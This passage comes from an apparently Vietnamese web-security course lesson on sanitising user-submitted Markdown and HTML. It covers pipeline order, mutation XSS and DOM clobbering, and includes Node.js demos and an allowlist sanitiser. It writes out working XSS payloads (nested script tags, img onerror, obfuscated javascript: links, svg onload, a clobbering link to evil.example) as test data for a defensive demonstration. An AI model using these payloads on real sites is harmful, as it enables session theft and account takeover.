  <li><strong>Executable URLs using pure Markdown syntax — zero angle brackets:</strong> even if you disable raw HTML completely, pure Markdown links like <code>[Click for grades](javascript:fetch('/api/admin/promote'))</code> contain <strong>no <code>&lt;</code> or <code>&gt;</code> characters at all</strong>. When the Markdown parser renders them, it produces <code>&lt;a href="javascript:fetch('/api/admin/promote')"&gt;</code>. Attackers also smuggle entities or tabs like <code>[Click](java&amp;#x09;script:alert(1))</code> or <code>[Click](data:text/html,&lt;script&gt;...&lt;/script&gt;)</code>.</li>
  <li><strong>Plugins and custom shortcodes re-opening the door:</strong> adding syntax highlighters, math renderers, Mermaid diagram plugins, or custom <code>[mention]</code>/<code>[embed]</code> replacements can inject raw HTML attributes that bypass Markdown&#39;s escaping.</li>
</ol>

<h4>The golden rule of Markdown security: pipeline order matters</h4>
<p>Never sanitise raw Markdown text <em>before</em> rendering it to HTML. Before rendering, <code>[Bonus](javascript:alert(1))</code> looks like harmless plain text to any HTML sanitiser; it only turns into an executable <code>&lt;a href="javascript:..."&gt;</code> <strong>after</strong> the Markdown renderer runs!</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">WRONG order</span><span class="lz-v"><strong>User Markdown → HTML Sanitiser → Markdown Renderer → Browser DOM.</strong> Fails completely! Pure Markdown links like <code>[x](javascript:alert(1))</code> pass the sanitiser untouched as plain text, then become live XSS links at the render step.</span></div>
  <div class="lz-layer"><span class="lz-k">RIGHT order (HTML output)</span><span class="lz-v"><strong>User Markdown → Markdown Renderer (HTML) → HTML Sanitiser (DOMPurify / sanitize-html) → Browser DOM.</strong> Because sanitisation runs <em>last</em> on the final HTML, both raw HTML injections and dangerous Markdown link schemes are caught in one place.</span></div>
  <div class="lz-layer"><span class="lz-k">RIGHT order (React AST)</span><span class="lz-v"><strong>User Markdown → <code>react-markdown</code> (without <code>rehype-raw</code>) → React elements.</strong> <code>react-markdown</code> builds a virtual React tree instead of using <code>dangerouslySetInnerHTML</code>, escapes raw HTML by default, and filters link protocols via <code>urlTransform</code>. If you ever add <code>rehype-raw</code> to support HTML inside Markdown, you <strong>must</strong> also append <code>rehype-sanitize</code> right after it.</span></div>
</div>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative React Markdown pattern (does not run without npm install)</span>
import ReactMarkdown from 'react-markdown';
import rehypeRaw from 'rehype-raw';
import rehypeSanitize from 'rehype-sanitize';

<span class="tok-comment">// Option A (safest default): no rehype-raw -&gt; raw HTML is rendered harmlessly as plain text</span>
export function SafeCommentMarkdown({ source }) {
  return &lt;ReactMarkdown&gt;{source}&lt;/ReactMarkdown&gt;;
}

<span class="tok-comment">// Option B (only if raw HTML inside Markdown is genuinely required):</span>
<span class="tok-comment">// ALWAYS place rehypeSanitize AFTER rehypeRaw!</span>
export function SafeArticleMarkdown({ source }) {
  return (
    &lt;ReactMarkdown rehypePlugins={[rehypeRaw, rehypeSanitize]}&gt;
      {source}
    &lt;/ReactMarkdown&gt;
  );
}</code></pre>

<p><strong>Should you sanitise on input (when saving to PostgreSQL) or on output (when rendering)?</strong> Think about what happens when a student clicks <em>"Edit post"</em>: if you ran an HTML sanitiser over their raw Markdown before saving, you would mangle code examples containing <code>&lt;div&gt;</code> or break editing. The clean production architecture is:</p>
<ul>
  <li><strong>Store the original raw Markdown</strong> in <code>body_md</code> (so editing stays lossless and you can re-render later whenever your security policy tightens).</li>
  <li><strong>Always sanitise AFTER rendering Markdown to HTML</strong> — either right before injecting into the DOM, or by storing a derived column <code>body_html_clean</code> alongside a <code>sanitizer_version</code> tag so you can batch re-sanitise existing posts whenever you upgrade DOMPurify or <code>sanitize-html</code>. Never treat a raw Markdown column as safe HTML.</li>
</ul>

<h3>4. Advanced attacks interviewers ask about: Mutation XSS (mXSS) and DOM Clobbering</h3>
<p>Even developers who use DOMPurify or <code>sanitize-html</code> can get tripped up by two subtle browser behaviours that senior engineers and AppSec interviewers love to ask about.</p>

<h4>Mutation XSS (mXSS — when safe HTML mutates into executable HTML during re-parsing)</h4>
<p>Think of airport customs inspecting a disassembled plastic toy inside a clear sealed bag: on the first X-ray scan, every piece looks harmless and stays separated. Later, a second machine unpacks and shakes the bag according to slightly different rules — and two pieces snap together into a live trigger. That is <strong>Mutation XSS (mXSS)</strong>.</p>
<p>HTML5 browsers do not always produce the same DOM tree when an HTML string is parsed, serialised back to a string, and <strong>parsed a second time</strong> (for example when you pass an HTML string into <code>element.innerHTML</code>). The trickiest mutations happen around <strong>foreign content namespaces</strong> — especially <code>&lt;svg&gt;</code>, <code>&lt;math&gt;</code>, <code>&lt;noscript&gt;</code>, <code>&lt;style&gt;</code>, and <code>&lt;textarea&gt;</code> — because HTML parsing rules change completely inside those contexts (for instance, <code>&lt;noscript&gt;</code> parses differently depending on whether JavaScript is enabled in the parser!).</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-3-sanitize-a2.webp" alt="Diagram of Mutation XSS (mXSS): markup that looks harmless during initial inspection mutates when re-parsed inside a browser DOM, showing why keeping sanitisers updated and pairing them with Content Security Policy provides essential layered defense."></p>
<p><em>Above:</em> how mXSS works and why layered defence matters. Markup passes an initial inspection safely, mutates during browser re-parsing to ignite a script, and is stopped only when you combine an up-to-date HTML5-aware sanitiser with a strong Content Security Policy (Lesson 2.4).</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Phase 1</span><span class="lz-t">Crafted nested markup</span><span class="lz-d">Attacker nests ambiguous tags such as <code>&lt;noscript&gt;</code>, <code>&lt;math&gt;</code>, or <code>&lt;style&gt;</code> with quoted attributes that look like inert text to one parser.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 2</span><span class="lz-t">First parse approves it</span><span class="lz-d">An outdated or mismatched sanitiser parses the tree, sees no executable tag, and serialises the markup back into an HTML string.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 3</span><span class="lz-t">Browser re-parses (mutates)</span><span class="lz-d">When assigned to <code>innerHTML</code>, the browser&#39;s HTML5 parser interprets the boundary differently and pops an <code>&lt;img onerror=...&gt;</code> out into the active DOM.</span></div>
  <div class="lz-step"><span class="lz-k">Phase 4</span><span class="lz-t">Defence in depth stops it</span><span class="lz-d">Forbidding <code>svg</code>/<code>math</code>/<code>style</code>/<code>noscript</code> when unneeded, keeping DOMPurify updated, avoiding post-sanitise string edits, and enforcing CSP neutralise the blast radius.</span></div>
</div>

<p><strong>Critical operational rule:</strong> <strong>NEVER modify an HTML string after sanitisation</strong> (no regex highlighters, no shortcode replacements, no manual string concatenation). Any edit after sanitisation can re-introduce plain XSS or create a brand-new mXSS mutation — you will see this happen live in Demo 3B below.</p>

<h4>DOM Clobbering (hijacking JavaScript globals with <code>id</code> and <code>name</code> attributes)</h4>
<p>What if your sanitiser strips every <code>&lt;script&gt;</code> and every <code>onerror</code> attribute, yet you allow users to set <code>id</code> or <code>name</code> attributes on tags like <code>&lt;a&gt;</code> or <code>&lt;form&gt;</code>? Because of a legacy browser feature called <strong>Named Property Access</strong>, any HTML element with <code>id="foo"</code> automatically becomes accessible as <code>window.foo</code> (if no global <code>foo</code> already exists) and elements like <code>&lt;form name="bar"&gt;</code> attach to <code>document.bar</code>!</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative DOM Clobbering scenario in browser code (does not run in Node.js)</span>
<span class="tok-comment">// Suppose user-submitted HTML was sanitised, but id="..." was still allowed:</span>
<span class="tok-comment">//   &lt;a id="APP_CONFIG" href=&quot;https://evil.example/payload.js&quot;&gt;&lt;/a&gt;</span>

<span class="tok-comment">// Later, your frontend script checks an optional global config object:</span>
const scriptUrl = window.APP_CONFIG?.href || '/static/app.js';
<span class="tok-comment">// window.APP_CONFIG is now the attacker&#39;s &lt;a&gt; element!</span>
<span class="tok-comment">// scriptUrl evaluates to "https://evil.example/payload.js" without a single &lt;script&gt; tag!</span></code></pre>

<p><strong>How to prevent DOM Clobbering:</strong> strip <code>id</code> and <code>name</code> from user HTML allowlists whenever you do not need anchors. If you must support heading anchor links in Markdown docs, automatically prefix every user-supplied <code>id</code> with a safe namespace like <code>user-content-</code> (the exact technique GitHub uses) or enable <code>SANITIZE_NAMED_PROPS: true</code> in DOMPurify.</p>

<h3>5. Run it yourself step by step on Node.js (no npm packages needed)</h3>
<p>To truly understand how a sanitiser works under the hood, you will run four self-contained Node.js scripts (Node.js ≥ 22.13 has <code>node:sqlite</code> built in without flags; an <code>ExperimentalWarning</code> line is normal; Node 22.5–22.12 needs <code>--experimental-sqlite</code>). We build a minimal allowlist sanitiser from scratch to <em>see every gear turning</em> — while remembering the production rule: <strong>in real apps, always use audited libraries like DOMPurify or <code>sanitize-html</code>, never a custom parser.</strong></p>

<h4>Demo 1: Watch a regex blocklist + wrong Markdown pipeline fail 5 out of 5 attacks</h4>
<p>Save and run <code>chay/sec-2-3-sanitize/01-regex-va-markdown-lo-hong.mjs</code>. Notice two subtle things in the output: in Case 1, stripping the inner <code>&lt;script&gt;&lt;/script&gt;</code> glues the outer fragments back into a brand-new live <code>&lt;script&gt;alert("pwn")&lt;/script&gt;</code>; in Case 4, the Markdown link contains zero angle brackets while passing through the filter, then turns into a live <code>href="javascript:..."</code> link during Markdown rendering.</p>

<pre><code class="language-javascript"><span class="tok-comment">// 01-regex-va-markdown-lo-hong.mjs</span>
<span class="tok-comment">// Demonstrates why regex blocklists and wrong Markdown pipeline order both get bypassed.</span>
<span class="tok-comment">// Run: node chay/sec-2-3-sanitize/01-regex-va-markdown-lo-hong.mjs</span>

<span class="tok-comment">// Common broken fix: strip &lt;script&gt; tags with a regex blocklist</span>
function badRegexSanitize(input) {
  return String(input).replace(/&lt;script&#92;b[^&gt;]*&gt;[&#92;s&#92;S]*?&lt;&#92;/script&gt;/gi, '');
}

<span class="tok-comment">// Minimal Markdown renderer: converts **bold**, [label](url), keeps raw HTML (like CommonMark default)</span>
function naiveMarkdownToHtml(md) {
  let html = String(md);
  html = html.replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;');
  html = html.replace(/&#92;[([^&#92;]]+)&#92;]&#92;(((?:[^()]+|&#92;([^()]*&#92;))+)&#92;)/g, '&lt;a href="$2"&gt;$1&lt;/a&gt;');
  return &#96;&lt;p&gt;&#36;{html}&lt;/p&gt;&#96;;
}

<span class="tok-comment">// WRONG pipeline: sanitise raw Markdown FIRST, then render Markdown to HTML</span>
function brokenPipeline(userMarkdown) {
  const cleaned = badRegexSanitize(userMarkdown);
  return naiveMarkdownToHtml(cleaned);
}

<span class="tok-comment">// Inspect output HTML for dangerous executable constructs</span>
function detectDangerousHtml(html) {
  const findings = [];
  if (/&lt;script&#92;b/i.test(html)) findings.push('raw &lt;script&gt; tag');
  if (/&#92;bon[a-z]+&#92;s*=/i.test(html)) findings.push('inline event handler (on*=)');
  if (/href&#92;s*=&#92;s*["']?&#92;s*(?:javascript|data)&#92;s*:/i.test(html)) {
    findings.push('dangerous URL scheme in href');
  }
  if (/&lt;svg&#92;b/i.test(html)) findings.push('executable &lt;svg&gt; tag');
  return findings;
}

const payloads = [
  {
    name: '1. Nested script tag (lồng thẻ tái tạo &lt;script&gt; sau regex 1 lượt)',
    input: '&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
  },
  {
    name: '2. Image onerror (không hề dùng thẻ &lt;script&gt;)',
    input: 'Ảnh phòng lab: &lt;img src=x onerror="fetch(&#92;'/api/steal&#92;')"&gt;',
  },
  {
    name: '3. Mixed-case javascript: link trong HTML thô',
    input: '&lt;a href="JaVaScRiPt:alert(1)"&gt;Tải slide bài giảng&lt;/a&gt;',
  },
  {
    name: '4. Markdown link độc (không có dấu &lt; &gt; lúc đi qua bộ lọc!)',
    input: '**Thông báo:** [Xem kết quả học bổng](javascript:fetch(&#92;'/api/promote&#92;'))',
  },
  {
    name: '5. Markdown trộn Raw HTML &lt;svg onload&gt;',
    input: 'Ghi chú nhóm **SWP391**: &lt;svg onload="alert(&#92;'xss&#92;')"&gt;',
  },
];

console.log('=== DEMO 1: BO LOC REGEX + PIPELINE MARKDOWN SAI THU TU ===');
let bypassed = 0;
for (const p of payloads) {
  const out = brokenPipeline(p.input);
  const issues = detectDangerousHtml(out);
  if (issues.length &gt; 0) bypassed++;
  console.log(&#96;&#92;n[Case &#36;{p.name}]&#96;);
  console.log(&#96;  Input : &#36;{p.input}&#96;);
  console.log(&#96;  Output: &#36;{out}&#96;);
  console.log(&#96;  Status: &#36;{issues.length &gt; 0 ? 'BYPASSED -&gt; ' + issues.join(', ') : 'BLOCKED'}&#96;);
}
console.log(&#96;&#92;nTong ket: &#36;{bypassed}/&#36;{payloads.length} payload vuot qua bo loc.&#96;);</code></pre>

<div class="out">=== DEMO 1: BO LOC REGEX + PIPELINE MARKDOWN SAI THU TU ===

[Case 1. Nested script tag (lồng thẻ tái tạo &lt;script&gt; sau regex 1 lượt)]
  Input : &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;
  Output: &lt;p&gt;&lt;script&gt;alert("pwn")&lt;/script&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; raw &lt;script&gt; tag

[Case 2. Image onerror (không hề dùng thẻ &lt;script&gt;)]
  Input : Ảnh phòng lab: &lt;img src=x onerror="fetch('/api/steal')"&gt;
  Output: &lt;p&gt;Ảnh phòng lab: &lt;img src=x onerror="fetch('/api/steal')"&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; inline event handler (on*=)

[Case 3. Mixed-case javascript: link trong HTML thô]
  Input : &lt;a href="JaVaScRiPt:alert(1)"&gt;Tải slide bài giảng&lt;/a&gt;
  Output: &lt;p&gt;&lt;a href="JaVaScRiPt:alert(1)"&gt;Tải slide bài giảng&lt;/a&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; dangerous URL scheme in href

[Case 4. Markdown link độc (không có dấu &lt; &gt; lúc đi qua bộ lọc!)]
  Input : **Thông báo:** [Xem kết quả học bổng](javascript:fetch('/api/promote'))
  Output: &lt;p&gt;&lt;strong&gt;Thông báo:&lt;/strong&gt; &lt;a href="javascript:fetch('/api/promote')"&gt;Xem kết quả học bổng&lt;/a&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; dangerous URL scheme in href

[Case 5. Markdown trộn Raw HTML &lt;svg onload&gt;]
  Input : Ghi chú nhóm **SWP391**: &lt;svg onload="alert('xss')"&gt;
  Output: &lt;p&gt;Ghi chú nhóm &lt;strong&gt;SWP391&lt;/strong&gt;: &lt;svg onload="alert('xss')"&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; inline event handler (on*=), executable &lt;svg&gt; tag

Tong ket: 5/5 payload vuot qua bo loc.</div>

<h4>Demo 2: Build a clean Markdown → HTML → Allowlist Sanitiser pipeline</h4>
<div class="callout danger"><strong>Educational toy — NOT safe for production!</strong> Because this script runs with zero npm packages, it uses a simplified regex tokeniser (<code>/&lt;(&#92;/?)([a-zA-Z][a-zA-Z0-9-]*)([^&gt;]*)&gt;/</code>) — the exact shortcut Section 1 warned you never to ship in real apps. Known limitations of this toy implementation: (1) <strong>attribute values containing <code>&gt;</code> break parsing</strong> (e.g. <code>&lt;a title="a &gt; b" href="..."&gt;</code> is split prematurely because <code>[^&gt;]</code> ignores quotes); (2) <strong>in-page anchor links like <code>href="#section"</code> are dropped</strong> because <code>new URL("#section")</code> throws; and (3) <strong>unbalanced / malformed HTML is only approximated</strong> rather than following the full HTML5 tree-construction algorithm, which risks parser differentials (mXSS). Use this code strictly to trace allowlist logic step by step; in production, always use <strong>DOMPurify</strong> or <strong>sanitize-html</strong>.</div>
<p>Now run <code>chay/sec-2-3-sanitize/02-bo-lam-sach-allowlist.mjs</code>. Notice four design choices that mirror real libraries like DOMPurify and <code>sanitize-html</code>: (1) Markdown renders to HTML <strong>first</strong>, and sanitisation runs <strong>last</strong>; (2) <code>DROP_CONTENT_TAGS</code> removes both the tag and inner payload of <code>&lt;script&gt;</code>, <code>&lt;style&gt;</code>, <code>&lt;svg&gt;</code>, <code>&lt;iframe&gt;</code>, <code>&lt;math&gt;</code>, and <code>&lt;noscript&gt;</code>; (3) <code>safeHref()</code> decodes HTML entities (<code>&amp;#106;</code>, <code>&amp;#x09;</code>), strips hidden ASCII control bytes, allows only <code>https:</code>, <code>http:</code>, <code>mailto:</code> or safe relative paths matching <code>/^&#92;/(?![&#92;/&#92;&#92;])/</code> (blocking both <code>//evil.example</code> and <code>/&#92;evil.example</code>); and (4) <code>ALLOWED_ATTRS</code> drops <code>id</code>, <code>name</code>, and every <code>on*</code> handler while attaching <code>rel="noopener noreferrer ugc nofollow"</code> to user-posted external links (guarding older browsers, hiding <code>Referer</code>, and marking UGC links against SEO spam).</p>

<pre><code class="language-javascript"><span class="tok-comment">// 02-bo-lam-sach-allowlist.mjs</span>
<span class="tok-comment">// EDUCATIONAL TOY (NOT SAFE FOR PRODUCTION): illustrates allowlist + minimal token scanning.</span>
<span class="tok-comment">// In production ALWAYS use audited DOMPurify or sanitize-html (never regex tag scanning).</span>
<span class="tok-comment">// Run: node chay/sec-2-3-sanitize/02-bo-lam-sach-allowlist.mjs</span>

import { pathToFileURL } from 'node:url';

const ALLOWED_TAGS = new Set([
  'p', 'br', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'h3', 'a',
]);
const VOID_TAGS = new Set(['br']);
<span class="tok-comment">// Tags whose inner text must also be discarded completely</span>
const DROP_CONTENT_TAGS = new Set(['script', 'style', 'iframe', 'svg', 'math', 'noscript']);
<span class="tok-comment">// Only allow href on &lt;a&gt; (blocks on*, style, id, name -&gt; prevents XSS &amp; DOM Clobbering)</span>
const ALLOWED_ATTRS = {
  a: new Set(['href']),
};

export function escapeHtml(str) {
  return String(str)
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

<span class="tok-comment">// Decode basic HTML entities (&amp;#106;, &amp;#x6a;, &amp;colon;) so "javascript:" cannot hide inside them</span>
function decodeHtmlEntities(str) {
  return String(str)
    .replace(/&amp;#x([0-9a-f]+);?/gi, (_, hex) =&gt; String.fromCodePoint(parseInt(hex, 16)))
    .replace(/&amp;#([0-9]+);?/g, (_, dec) =&gt; String.fromCodePoint(parseInt(dec, 10)))
    .replace(/&amp;colon;/gi, ':')
    .replace(/&amp;tab;/gi, '&#92;t')
    .replace(/&amp;newline;/gi, '&#92;n')
    .replace(/&amp;amp;/gi, '&amp;');
}

export function safeHref(rawUrl) {
  <span class="tok-comment">// 1. Decode entities, then strip whitespace and ASCII control chars (0x00-0x20)</span>
  const decoded = decodeHtmlEntities(rawUrl);
  const compact = decoded.replace(/[&#92;u0000-&#92;u0020]+/g, '');
  if (!compact) return null;

  <span class="tok-comment">// 2. Allow relative paths starting with "/" but BLOCK "//" and "/&#92;"</span>
  if (/^&#92;/(?![&#92;/&#92;&#92;])/.test(compact)) {
    return decoded.trim();
  }

  <span class="tok-comment">// 3. For absolute URLs, allow only protocols in the allowlist</span>
  try {
    const parsed = new URL(compact);
    if (parsed.protocol === 'https:' || parsed.protocol === 'http:' || parsed.protocol === 'mailto:') {
      return parsed.href;
    }
  } catch {
    return null;
  }
  return null;
}

<span class="tok-comment">// Step 1 of the RIGHT pipeline: render Markdown to HTML first</span>
export function renderMarkdown(md) {
  let out = String(md);
  out = out.replace(/&#96;([^&#96;]+)&#96;/g, (_, c) =&gt; &#96;&lt;code&gt;&#36;{escapeHtml(c)}&lt;/code&gt;&#96;);
  out = out.replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;');
  out = out.replace(/&#92;*([^*]+)&#92;*/g, '&lt;em&gt;$1&lt;/em&gt;');
  out = out.replace(/&#92;[([^&#92;]]+)&#92;]&#92;(((?:[^()]+|&#92;([^()]*&#92;))+)&#92;)/g, (_, label, url) =&gt; {
    return &#96;&lt;a href="&#36;{escapeHtml(url)}"&gt;&#36;{label}&lt;/a&gt;&#96;;
  });
  return &#96;&lt;p&gt;&#36;{out}&lt;/p&gt;&#96;;
}

function parseAttributes(attrText) {
  const attrs = [];
  const re = /([a-zA-Z0-9_-]+)(?:&#92;s*=&#92;s*(?:"([^"]*)"|'([^']*)'|([^&#92;s"'=&lt;&gt;&#96;]+)))?/g;
  let m;
  while ((m = re.exec(attrText)) !== null) {
    const name = m[1].toLowerCase();
    const val = m[2] ?? m[3] ?? m[4] ?? '';
    attrs.push([name, val]);
  }
  return attrs;
}

<span class="tok-comment">// Step 2 of the RIGHT pipeline: tokenise and filter strictly by allowlist</span>
export function sanitizeHtmlAllowlist(dirtyHtml) {
  const input = String(dirtyHtml);
  const out = [];
  const openStack = [];
  let dropDepth = 0;
  let dropTagName = null;

  const tokenRe = /&lt;(&#92;/?)([a-zA-Z][a-zA-Z0-9-]*)([^&gt;]*)&gt;|([^&lt;]+)|(&lt;)/g;
  let m;
  while ((m = tokenRe.exec(input)) !== null) {
    const [, closingSlash, rawTag, rawAttrs, textChunk, strayLt] = m;

    if (textChunk !== undefined) {
      if (dropDepth === 0) out.push(escapeHtml(textChunk));
      continue;
    }
    if (strayLt !== undefined) {
      if (dropDepth === 0) out.push('&amp;lt;');
      continue;
    }

    const tag = rawTag.toLowerCase();
    const isClose = closingSlash === '/';

    if (dropDepth &gt; 0) {
      if (isClose &amp;&amp; tag === dropTagName) {
        dropDepth--;
        if (dropDepth === 0) dropTagName = null;
      } else if (!isClose &amp;&amp; tag === dropTagName) {
        dropDepth++;
      }
      continue;
    }

    if (!isClose &amp;&amp; DROP_CONTENT_TAGS.has(tag)) {
      dropDepth = 1;
      dropTagName = tag;
      continue;
    }

    if (!ALLOWED_TAGS.has(tag)) continue;

    if (isClose) {
      const idx = openStack.lastIndexOf(tag);
      if (idx !== -1) {
        while (openStack.length &gt; idx) out.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
      }
      continue;
    }

    const allowedSet = ALLOWED_ATTRS[tag];
    const cleanAttrs = [];
    let hasExternalHref = false;

    if (allowedSet) {
      for (const [attrName, attrVal] of parseAttributes(rawAttrs)) {
        if (!allowedSet.has(attrName)) continue;
        if (attrName === 'href') {
          const checked = safeHref(attrVal);
          if (checked) {
            cleanAttrs.push(&#96;href="&#36;{escapeHtml(checked)}"&#96;);
            if (/^https?:/i.test(checked)) hasExternalHref = true;
          }
        }
      }
    }

    if (tag === 'a' &amp;&amp; hasExternalHref) {
      <span class="tok-comment">// Guard older browsers (noopener), hide Referer (noreferrer), mark UGC links (ugc nofollow)</span>
      cleanAttrs.push('rel="noopener noreferrer ugc nofollow"');
    }

    const attrStr = cleanAttrs.length ? ' ' + cleanAttrs.join(' ') : '';
    out.push(&#96;&lt;&#36;{tag}&#36;{attrStr}&gt;&#96;);
    if (!VOID_TAGS.has(tag)) openStack.push(tag);
  }

  while (openStack.length &gt; 0) out.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
  return out.join('');
}

export function safeMarkdownPipeline(userMarkdown) {
  const renderedHtml = renderMarkdown(userMarkdown);
  return sanitizeHtmlAllowlist(renderedHtml);
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  const samples = [
    {
      label: 'Hop le 1: Markdown binh thuong',
      input: 'Xem **huong dan** va &#96;npm test&#96; tai [tai lieu OWASP](https://owasp.org/Top10/2025/).',
    },
    {
      label: 'Hop le 2: Link noi bo tuong doi',
      input: 'Mo phong tai [Phong B301](/rooms/B301) cho nhom *SWP391*.',
    },
    {
      label: 'Doc 1: Nested &lt;script&gt; tag',
      input: '&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
    },
    {
      label: 'Doc 2: &lt;img onerror&gt;',
      input: 'Anh phong lab: &lt;img src=x onerror="fetch(&#92;'/api/steal&#92;')"&gt;',
    },
    {
      label: 'Doc 3: Mixed-case + HTML entity javascript:',
      input: '&lt;a href="&amp;#106;aVa&amp;#x09;ScRiPt:alert(1)"&gt;Tai slide&lt;/a&gt;',
    },
    {
      label: 'Doc 4: Markdown link javascript:',
      input: '**Thong bao:** [Xem hoc bong](javascript:fetch(&#92;'/api/promote&#92;'))',
    },
    {
      label: 'Doc 5: Markdown tron &lt;svg onload&gt; &amp; DOM clobbering id/name',
      input: '&lt;a id="config" name="api" href=&quot;/ok&quot;&gt;OK&lt;/a&gt; &lt;svg onload="alert(1)"&gt;bad&lt;/svg&gt;',
    },
  ];

  console.log('=== DEMO 2: PIPELINE DUNG (MARKDOWN -&gt; HTML -&gt; ALLOWLIST SANITISE) ===');
  for (const s of samples) {
    const clean = safeMarkdownPipeline(s.input);
    console.log(&#96;&#92;n[&#36;{s.label}]&#96;);
    console.log(&#96;  In : &#36;{s.input}&#96;);
    console.log(&#96;  Out: &#36;{clean}&#96;);
  }
}</code></pre>

<div class="out">=== DEMO 2: PIPELINE DUNG (MARKDOWN -&gt; HTML -&gt; ALLOWLIST SANITISE) ===

[Hop le 1: Markdown binh thuong]
  In : Xem **huong dan** va &#96;npm test&#96; tai [tai lieu OWASP](https://owasp.org/Top10/2025/).
  Out: &lt;p&gt;Xem &lt;strong&gt;huong dan&lt;/strong&gt; va &lt;code&gt;npm test&lt;/code&gt; tai &lt;a href="https://owasp.org/Top10/2025/" rel="noopener noreferrer ugc nofollow"&gt;tai lieu OWASP&lt;/a&gt;.&lt;/p&gt;

[Hop le 2: Link noi bo tuong doi]
  In : Mo phong tai [Phong B301](/rooms/B301) cho nhom *SWP391*.
  Out: &lt;p&gt;Mo phong tai &lt;a href=&quot;/rooms/B301&quot;&gt;Phong B301&lt;/a&gt; cho nhom &lt;em&gt;SWP391&lt;/em&gt;.&lt;/p&gt;

[Doc 1: Nested &lt;script&gt; tag]
  In : &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;
  Out: &lt;p&gt;ipt&amp;gt;alert(&amp;quot;pwn&amp;quot;)ipt&amp;gt;&lt;/p&gt;

[Doc 2: &lt;img onerror&gt;]
  In : Anh phong lab: &lt;img src=x onerror="fetch('/api/steal')"&gt;
  Out: &lt;p&gt;Anh phong lab: &lt;/p&gt;

[Doc 3: Mixed-case + HTML entity javascript:]
  In : &lt;a href="&amp;#106;aVa&amp;#x09;ScRiPt:alert(1)"&gt;Tai slide&lt;/a&gt;
  Out: &lt;p&gt;&lt;a&gt;Tai slide&lt;/a&gt;&lt;/p&gt;

[Doc 4: Markdown link javascript:]
  In : **Thong bao:** [Xem hoc bong](javascript:fetch('/api/promote'))
  Out: &lt;p&gt;&lt;strong&gt;Thong bao:&lt;/strong&gt; &lt;a&gt;Xem hoc bong&lt;/a&gt;&lt;/p&gt;

[Doc 5: Markdown tron &lt;svg onload&gt; &amp; DOM clobbering id/name]
  In : &lt;a id="config" name="api" href=&quot;/ok&quot;&gt;OK&lt;/a&gt; &lt;svg onload="alert(1)"&gt;bad&lt;/svg&gt;
  Out: &lt;p&gt;&lt;a href=&quot;/ok&quot;&gt;OK&lt;/a&gt; &lt;/p&gt;</div>

<p>Read every single line of that output: legitimate bold, italics, inline code, and both external and internal links survive intact (with <code>rel="noopener noreferrer ugc nofollow"</code> automatically attached to user-posted external links), while all five attacks — including HTML-entity-obfuscated <code>&amp;#106;aVa&amp;#x09;ScRiPt:</code>, Markdown <code>javascript:</code> links, <code>&lt;svg onload&gt;</code>, and DOM Clobbering <code>id</code>/<code>name</code> — are completely neutralised.</p>

<h4>Demo 3: Storing Markdown in SQLite + the deadly "post-sanitise string edit" trap</h4>
<p>Run <code>chay/sec-2-3-sanitize/03-luu-csdl-va-bay-hau-sanitise.mjs</code>. Part A shows the clean database layout (keep raw <code>body_md</code> for editing + <code>body_html_clean</code> with <code>sanitizer_version</code> for rendering). Part B proves why running a custom shortcode or auto-linker <em>after</em> sanitisation brings XSS right back: the browser decodes <code>&amp;quot;</code> inside <code>href="javascript:fetch(&amp;quot;/api/me&amp;quot;)"</code> before running the URL!</p>

<pre><code class="language-javascript"><span class="tok-comment">// 03-luu-csdl-va-bay-hau-sanitise.mjs</span>
<span class="tok-comment">// Demonstrates (A) storing raw Markdown + sanitised HTML in SQLite, and (B) post-sanitise XSS re-introduction.</span>
<span class="tok-comment">// Run: node chay/sec-2-3-sanitize/03-luu-csdl-va-bay-hau-sanitise.mjs</span>

import { DatabaseSync } from 'node:sqlite';
import { safeMarkdownPipeline, sanitizeHtmlAllowlist } from './02-bo-lam-sach-allowlist.mjs';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE posts (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    author TEXT NOT NULL,
    body_md TEXT NOT NULL,
    body_html_clean TEXT NOT NULL,
    sanitizer_version TEXT NOT NULL
  );
&#96;);

const insertPost = db.prepare(&#96;
  INSERT INTO posts (author, body_md, body_html_clean, sanitizer_version)
  VALUES (?, ?, ?, ?)
&#96;);
const listPosts = db.prepare('SELECT id, author, body_md, body_html_clean, sanitizer_version FROM posts');

const submissions = [
  {
    author: 'minh@fpt.edu.vn',
    md: 'Nhom minh cap nhat **tien do tuan 4** tai [Repo SWP391](https://github.com/org/labflow).',
  },
  {
    author: 'mallory@fpt.edu.vn',
    md: 'Xem [diem danh](javascript:fetch(&#92;'/api/admin&#92;')) &lt;img src=x onerror="alert(1)"&gt;',
  },
];

for (const s of submissions) {
